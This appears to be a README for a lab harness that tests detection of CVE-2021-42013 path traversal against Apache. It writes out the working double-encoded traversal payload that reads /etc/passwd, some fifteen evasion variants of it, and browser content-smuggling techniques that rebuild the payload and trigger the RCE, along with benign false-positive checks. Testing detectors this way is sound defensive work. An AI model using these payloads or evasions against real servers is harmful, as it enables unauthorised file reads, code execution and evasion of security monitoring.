# Category 1 — Natively Supported by a Real Browser

All **31 true-positive** evasion cases whose technique *is the request target*,
plus **7 false-positive** benign-page checks. A real headful Google Chrome
dispatches each variant verbatim and Apache serves `/etc/passwd` — **no raw TCP
required**.

## Harness

| File | Purpose |
|------|---------|
| `testlib.sh` | `bcase <name> <url>` records a navigation; `browser_finish` launches the headful Chrome session |
| `browser_check.mjs` | Playwright runner: one `goto` per case in a real Chrome window; checks `root:x:` in the rendered body; saves `<name>.req` (request dispatched) and `<name>.log` (response + body) |
| `run_all.sh` | Master runner: preflight (kill Playwright-spawned test browsers, restart Apache) + runs the three suites; regenerates `results.csv` |
| `run_tests.sh` | Strict suite: 16 cases, all must leak |
| `run_all_leak.sh` | All-leak suite: 15 cases, all must leak |
| `run_fp.sh` | False positives: 7 benign-page checks |

Each test case runs in a **fresh incognito browser context** (browser cache and
cookies cleared before every request). Per case the runner records the **source
IP of the request**, the **destination IP of the response peer**, the **UTC
request-sent / response-received timestamps**, PASS/FAIL, the reason, and the
evidence path — one row per case in `results.csv` (11 columns) for analysis.

Common target core (7 encoded segments): `/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
The `%%32%65` bytes are sent literally by Chrome; Apache's double URL-decode
(pass 1 → `%2e`, pass 2 → `.`) collapses each segment to `..`.

---

## 1. Traversal Depth Evasion

- **Evasion name:** Traversal Depth (4 / 7 / 11 encoded segments)
- **Test cases:** `method_c5_depth_4`, `method_c5_depth_7`, `method_c5_depth_11`
  (strict); `method_a5_depth_4/7/11` (all-leak)
- **What it does / how applied:** Varies how many double-encoded `..` segments the
  URL climbs out of the web root. Applied by visiting
  `/icons/` + N × `.%%32%65` + `/etc/passwd`. Depth 4 = 4 segments, depth 7 = 7
  (standard), depth 11 = 11. Apache's decode+normalize consumes every level.
- **Verify evasion is applied:** the Chrome `.req` shows the exact segment count
  on the wire (e.g. 4 / 7 / 11 `.%%32%65` segments) with the Chrome UA + `sec-ch-ua`.
- **Verify leak:** HTTP 200 body contains `root:x:0:0:root:...` (`grep -c root:x: <case>.log` = 1).

## 2. No-Dot Segment Evasion

- **Evasion name:** No-dot double-encoded segments
- **Test cases:** `method_c5_nodot`, `method_a5_nodot`
- **What it does / how applied:** Each segment is `%%32%65%%32%65` (two encoded-dot
  pairs back to back) which double-decodes to `..` with **no literal `.`** in the
  request — bypassing filters keyed on the `%2e%2e` / `..` signature. Applied by
  visiting `/icons/%%32%65%%32%65/.../etc/passwd`.
- **Verify evasion is applied:** `.req` shows `GET /icons/%%32%65%%32%65/…/etc/passwd HTTP/1.1`
  (zero literal dots in the traversal segments).
- **Verify leak:** response body contains `root:x:0:0:root:...`.

## 3. Hex-Case Dot Evasion

- **Evasion name:** Upper / mixed-case hex-encoded dots
- **Test cases:** `method_c5_hex_upper`, `method_c5_hex_mixed` (strict);
  `method_a5_hex_mixed` (all-leak)
- **What it does / how applied:** The second-level `%2e` is written with uppercase
  hex `%45` (`%%32%45`) or mixed `%%32%65`/`%%32%45`. Apache URL-decodes both cases
  identically; a detector matching only lowercase `%2e` misses it.
- **Verify evasion is applied:** `.req` shows `%%32%45` segments (upper) or a
  `%%32%65`/`%%32%45` mix (mixed).
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 4. Query-Suffix Evasion

- **Evasion name:** Query string appended to the target
- **Test cases:** `method_c5_query`, `method_a5_query` (`?x=1`);
  `method_c5_empty_query`, `method_a5_empty_query` (`?`);
  `chained_c4_query_target`, `chained_a4_query_target` (Chained-suite query variant)
- **What it does / how applied:** Appends `?x=1` (or a bare `?`) after
  `/etc/passwd`. Apache ignores the query when resolving the file, so the
  traversal still reads `/etc/passwd`. Applied by visiting the target with the
  suffix.
- **Verify evasion is applied:** `.req` shows the query on the wire
  (`…/etc/passwd?x=1` or `…/etc/passwd?`).
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 5. Fragment Evasion

- **Evasion name:** URL fragment (`#x`) appended to the target
- **Test cases:** `method_c5_fragment`, `method_a5_fragment`
- **What it does / how applied:** Adds `#x` after `/etc/passwd`. The fragment is
  client-side only — Chrome strips it before sending (the dispatch URL has no
  `#x`), but the plain traversal target is still sent and leaks.
- **Verify evasion is applied:** `.req` shows no `#x` on the wire (proves Chrome
  consumed it client-side) while the encoded traversal remains.
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 6. Path-Prefix Evasion

- **Evasion name:** Leading `/./` and `//` prefixes
- **Test cases:** `method_c5_leading_dot`, `method_a5_leading_dot` (`/./icons/…`);
  `method_c5_double_slash`, `method_a5_double_slash` (`//icons/…`)
- **What it does / how applied:** Prepends `/./` or `//` to the path. Chrome drops
  `/./` but preserves `//`; Apache tolerates both and still double-decodes the
  traversal. Applied by visiting `/./icons/...` or `//icons/...`.
- **Verify evasion is applied:** `.req` shows `//icons/…` preserved, or a
  normalized path for the `/./` variant.
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 7. Traversal-Tail Evasion

- **Evasion name:** `../` tail, `%2e%2e` tail, `./` segment
- **Test cases:** `method_c5_plain_dot_tail`, `method_a5_plain_dot_tail` (`/../etc/passwd`);
  `method_c5_single_enc_tail`, `method_a5_single_enc_tail` (`/%2e%2e/etc/passwd`);
  `method_c5_dot_dot_segment` (`/./etc/passwd`)
- **What it does / how applied:** Places an extra traversal element at the end of
  the path. Chrome normalizes these client-side (drops `..`/`%2e%2e`/`./` before
  sending); enough encoded segments remain to reach `/etc/passwd`.
- **Verify evasion is applied:** `.req` shows Chrome's normalized path (a shorter
  encoded segment run than the URL fed in).
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 8. Absolute-Form Evasion

- **Evasion name:** Absolute-form URL target
- **Test cases:** `method_c5_absform`, `method_a5_absform`
- **What it does / how applied:** The target is given as a full absolute URI
  (`http://localhost:8080/icons/…/etc/passwd`). Chrome emits origin-form
  (`GET /icons/…`) on the wire to an origin server; Apache decodes the path.
- **Verify evasion is applied:** `.req` shows the origin-form request line with
  the encoded target; navigation used the absolute URL.
- **Verify leak:** body contains `root:x:0:0:root:...`.

## 9. Semicolon Path-Parameter Evasion

- **Evasion name:** Semicolon matrix parameter in a segment
- **Test cases:** `method_a6_semicolon_mid`
- **What it does / how applied:** Embeds `;x` inside an encoded segment
  (`/icons/.%%32%65;x/…`). Chrome sends it verbatim; Apache treats `;x` as a path
  parameter and still double-decodes the surrounding traversal.
- **Verify evasion is applied:** `.req` shows `GET /icons/.%%32%65;x/…/etc/passwd HTTP/1.1`.
- **Verify leak:** body contains `root:x:0:0:root:...`.

---

## False-positive checks (benign test page)

- **Test cases:** `fp1_testpage`, `fp2_testpage_query`, `fp3_testpage_fragment`,
  `fp4_testpage_leading_dot`, `fp5_testpage_double_slash`, `fp6_testpage_nodot`,
  `fp7_testpage_plain_dot`
- **What they do / how applied:** The identical encoded-traversal technique aimed
  at the benign page `/usr/local/apache2/htdocs/fptest.html` (marker `FPTEST`, no
  `root:x:`) instead of `/etc/passwd`.
- **Verify evasion is applied:** `.req` shows the encoded traversal dispatched by
  Chrome to the `fptest.html` target.
- **Verify leak (expected none):** response body contains `FPTEST` and does **not**
  contain `root:x:` — a technique-based detector would flag this benign content
  (false positive demonstrated).

## Run results (headful Chrome 152)

```
run_tests.sh     -> Results: 16 passed, 0 failed   (all root:x: leaked)
run_all_leak.sh  -> Results: 15 passed, 0 failed   (all root:x: leaked)
run_fp.sh        -> Results:  7 passed, 0 failed   (benign page served, no leak)
```

---

## Content-Smuggling suites (Category 1)

The **30 priority-1 content-smuggling cases** across the five techniques
(specified by the project owner), plus 30 benign FP mirrors. These are the
cases whose evasion technique is the *client-side content-smuggling layer*: a
deliverer page (attacker origin `:8090` or same-origin `:8080/smuggle/`)
reconstructs the CVE-2021-42013 traversal target in a real browser and either
triggers a JS navigation to `/icons/...` (**N** flow) or fires the real RCE and
rebuilds the wrapped output (**R** flow).

| File | Purpose |
|------|---------|
| `deliverer/` | page generator, attacker server, `wrap.cgi` output smuggler (see its README) |
| `browser_smuggle.mjs` | Playwright runner for N/R flows: waits for the JS-triggered navigation or `#recon-done`, captures ALL requests, checks `root:x:` |
| `run_smuggle.sh` | TP suite: 30 cases (6 per technique), all must leak |
| `run_smuggle_fp.sh` | FP suite: 30 benign mirrors aimed at `fptest.html`, must show FPTEST / no leak |
| `run_smuggle_baseline.sh` | gate: plain navigation must leak before any smuggle suite runs |

`testlib.sh` gains `smuggle_case <N|R> <name> <url>` and `smuggle_finish`
(runs `browser_smuggle.mjs`). `preflight.sh` gains `deploy_smuggle_lab`,
`start_deliverer`, `stop_deliverer`, `smuggle_base`, honouring
`SMUGGLE_MODE=attacker|sameorigin` (default attacker).

### Techniques → cases (TP)

1. **Benign-Looking HTML**: `plain_benign_html_page`, `hidden_base64_text_blob`,
   `javascript_blob_reconstruction`, `delayed_reconstruction_trigger`,
   `split_payload_chunks`, `benign_mime_html_reconstruction`
2. **Encoded Embedding (data without semantics)**: `base64_payload_javascript_string`,
   `hex_encoded_payload_array`, `url_encoded_payload_string`, `split_encoded_chunks`,
   `reversed_reordered_encoded_chunks`, `encoded_payload_data_attribute_comment`
3. **Browser-API Reconstruction**: `blob_api_reconstruction`,
   `arraybuffer_uint8array_reconstruction`, `data_uri_download`,
   `canvas_api_assisted_reconstruction`, `web_worker_reconstruction`,
   `indexeddb_localstorage_staged_reconstruction`
4. **Fragmented Delivery (semantic diffusion)**: `payload_split_script_variables`,
   `payload_split_html_elements`, `payload_split_multiple_http_responses`,
   `interleaved_benign_malicious_chunks`, `out_of_order_chunk_delivery`,
   `delayed_chunk_reconstruction`
5. **Legit File Types for Smuggled Output**: `html_reconstructs_txt_output`,
   `html_reconstructs_zip_output`, `html_reconstructs_rar_output`,
   `html_reconstructs_doc_rtf_output`, `html_reconstructs_js_cmd_output`,
   `mime_mismatch_smuggled_output`

FP mirrors are the identical pages with `_fp` suffixes aimed at `fptest.html`.

### Verify the evasion is applied

Each `test_<case>/<name>.req` lists **every request** the browser dispatched
(the smuggle page, each `/frag/<case>/<i>` fragment, the RCE POST, and the final
`/icons/...` navigation), proving the on-wire bytes never contain the full
traversal URL in plain form. Each `.log` holds the final rendered/reconstructed
body. The `root:x:` signature must appear only in the *final* content.

## Run results (content-smuggling, headful Chrome)

```
run_smuggle.sh         -> Results: 30 passed, 0 failed  (all 5 techniques leak)
run_smuggle_fp.sh      -> Results: 30 passed, 0 failed  (benign content, no leak)
run_smuggle_baseline.sh-> Results:  1 passed, 0 failed  (gate)
```